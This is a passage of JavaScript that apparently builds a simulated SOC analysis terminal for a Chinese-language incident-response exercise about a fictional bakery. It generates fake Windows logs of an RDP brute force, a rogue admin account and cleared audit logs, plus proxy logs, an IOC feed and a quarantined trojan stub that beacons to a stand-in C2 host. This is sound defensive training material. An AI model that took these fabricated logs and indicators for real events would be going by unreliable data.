  rows.splice(1, rows.length - 1, ...rows.slice(1).sort());

  /* 美玲電腦的 Windows 安全性紀錄（SIEM 匯出） */
  const ev = ['TimeCreated,EventID,Account,LogonType,SourceIP,Detail', '2026-12-04 17:58:03,4624,mei,2,-,本機登入'];
  for (let i = 0; i < 23; i++) ev.push(`2026-12-07 03:${pad2(2 + Math.floor(i / 3))}:${pad2((i * 19) % 60)},4625,${['administrator', 'admin', 'mei'][i % 3]},10,198.51.100.23,登入失敗`);
  ev.push('2026-12-07 03:10:02,4624,mei,10,198.51.100.23,登入成功');
  ev.push('2026-12-07 03:12:30,4720,mei,-,-,建立帳號 support');
  ev.push('2026-12-07 03:12:45,4732,mei,-,-,support 加入 Administrators 群組');
  ev.push('2026-12-07 03:15:10,4624,support,10,198.51.100.23,登入成功');
  ev.push('2026-12-07 03:31:55,1102,support,-,-,稽核紀錄已清除');
  ev.push('2026-12-07 08:31:40,4624,mei,2,-,本機登入');

  const proxy = [
    '2026-12-08 09:40:12 10.0.3.21 GET https://www.einvoice-help.example/ 200',
    '2026-12-08 10:02:47 10.0.3.21 GET https://update-invoice.example/dl/setup.exe 200',
    '2026-12-08 10:03:05 10.0.3.21 POST https://cdn-sync.example/api/beacon 200',
    '2026-12-08 10:05:10 10.0.3.21 POST https://cdn-sync.example/api/beacon 200',
    '2026-12-08 10:11:31 10.0.2.15 GET https://pos-vendor.example/patch/notes 200',
    '2026-12-08 10:20:44 10.0.1.33 GET https://update-invoice.example/dl/setup.exe 403',
    '2026-12-08 10:31:02 10.0.3.21 POST https://cdn-sync.example/api/beacon 200',
    '2026-12-08 11:02:18 10.0.1.40 GET https://news.example/ 200'
  ];

  window.TERM_MACHINES.soc01 = {
    host: 'soc01', user: 'an', home: '/home/an', groups: ['an', 'soc'], cwd: '/data',
    date0: 'Dec 01 09:00', now: 'Mon Dec  7 09:20:05 CST 2026', nowShort: 'Dec 07 09:20',
    motd: '山貓烘焙｜SOC 資料分析主機（唯讀）\n/data 底下是外包 SOC 每天匯出的資料，打 ls /data 看看。',
    uname: 'Linux soc01 5.15.0-91-generic x86_64 GNU/Linux', uptime: ' 09:20:05 up 6 days,  1 user,  load average: 0.08, 0.05, 0.01',
    ids: { an: 'uid=1002(an) gid=1002(an) groups=1002(an),1010(soc)' },
    last: 'an       pts/0        10.0.0.15        Mon Dec  7 09:15   still logged in\n\nwtmp begins Tue Dec  1 09:00:00 2026',
    topHead: 'top - 09:20:05 up 6 days,  1 user,  load average: 0.08, 0.05, 0.01\nTasks: {TASKS} total\n%Cpu(s): {CPU} us, {IDLE} id',
    files: {
      '/home/an': { dir: true, o: 'an', m: 'drwxr-x---' },
      '/data': { dir: true, o: 'root', g: 'soc', m: 'drwxr-xr-x' },
      '/data/README.txt': D('外包 SOC 匯出資料說明\n\nalerts-1207.csv        12/07 告警清單（time,severity,rule,host,src,status）\nmei-pc-security.csv    美玲電腦的 Windows 安全性紀錄（SIEM 即時收集）\nioc-feed.txt           SOC 提供的威脅情資（IOC）\nproxy-1208.log         12/08 上網紀錄\n\n欄位之間用逗號分隔。取某一欄可以用 cut -d, -f欄位編號', { g: 'soc' }),
      '/data/alerts-1207.csv': D(rows.join('\n'), { g: 'soc', d: 'Dec 07 09:00' }),
      '/data/mei-pc-security.csv': D(ev.join('\n'), { g: 'soc', d: 'Dec 07 09:00' }),
      '/data/ioc-feed.txt': D('# SOC 威脅情資 2026-12-08：假冒電子發票更新的木馬\n# 類型,值,說明\nsha256,4b1d8f0e9c27a6d35e8c1f02b7a94d6e3c58f1a20d97b6e4c3a81f5d02e9b7c6,setup.exe（假的發票系統更新）\ndomain,update-invoice.example,下載木馬的網站\ndomain,cdn-sync.example,木馬回報用的指揮伺服器（C2）\nip,192.0.2.140,cdn-sync.example 的 IP', { g: 'soc', d: 'Dec 08 09:30' }),
      '/data/proxy-1208.log': D(proxy.join('\n'), { g: 'soc', d: 'Dec 08 12:00' }),
      '/quarantine': { dir: true, o: 'root', g: 'soc', m: 'drwxr-x---' },
      '/quarantine/store-02_setup.exe': D('MZ\u0090\u0000\u0003\u0000\u0000\u0000\u0004\u0000', { g: 'soc', m: '-r--r-----', s: 812544, d: 'Dec 08 10:03', ft: 'PE32 executable (GUI) Intel 80386, for MS Windows',
        sha: '4b1d8f0e9c27a6d35e8c1f02b7a94d6e3c58f1a20d97b6e4c3a81f5d02e9b7c6', strs: '!This program cannot be run in DOS mode.\nhttps://cdn-sync.example/api/beacon\nPOST\nUser-Agent: Mozilla/5.0\n電子發票系統更新程式' })
    },
    procs: [], sockets: [], services: {}, cron: {}
  };
})();
